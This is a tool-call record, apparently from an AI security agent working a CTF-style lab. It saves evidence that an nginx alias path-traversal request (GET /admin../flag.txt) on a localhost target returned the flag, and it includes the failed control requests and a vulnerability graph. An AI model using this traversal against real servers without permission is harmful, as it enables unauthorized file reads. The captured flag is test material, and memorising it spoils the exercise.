# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:33002/admin../flag.txt\n动作: packet 模式发送原始请求 `GET /admin../flag.txt HTTP/1.1` + `Host: 127.0.0.1:33002`（利用 /admin 目录 alias 缺失尾斜杠的 nginx 路径穿越写法）\n观测: HTTP/1.1 200 OK，Content-Type: text/plain，Content-Length: 43，Content-Length 对应正文 `flag{9c29301f-3fea-47b5-924d-413607e3db56}`；同批对照 /admin../flag 返回 404(153B)、/admin../index.php 返回 PHP-FPM 404 \"File not found.\"(27B)、/images../flag.txt 未读成功\n控制含义: 目标 flag 已通过未授权路径穿越读取取得，任务取证目标达成；同时证明该 alias 配置可越权读取 web 根目录下的静态敏感文件","evidence_id":"flag_via_admin_alias_traversal","identifier":"flag_via_admin_alias_traversal","state_delta":"{\"nodes\":[{\"id\":\"host:127.0.0.1:33002\",\"type\":\"host\",\"attributes\":{\"url\":\"http://127.0.0.1:33002/\",\"server\":\"nginx/1.18.0\",\"php\":\"7.4.33\"}},{\"id\":\"vuln:nginx-alias-traversal:/admin\",\"type\":\"vulnerability\",\"attributes\":{\"type\":\"path_traversal\",\"url\":\"http://127.0.0.1:33002/admin../flag.txt\",\"impact\":\"unauthorized read of files under /var/www/html\"}},{\"id\":\"artifact:flag\",\"type\":\"artifact\",\"attributes\":{\"value\":\"flag{9c29301f-3fea-47b5-924d-413607e3db56}\",\"path\":\"/admin../flag.txt\"}}],\"edges\":[{\"from\":\"host:127.0.0.1:33002\",\"type\":\"has_vulnerability\",\"to\":\"vuln:nginx-alias-traversal:/admin\"},{\"from\":\"vuln:nginx-alias-traversal:/admin\",\"type\":\"accesses\",\"to\":\"artifact:flag\"}]}","tool_name":"do_http_request"}
```

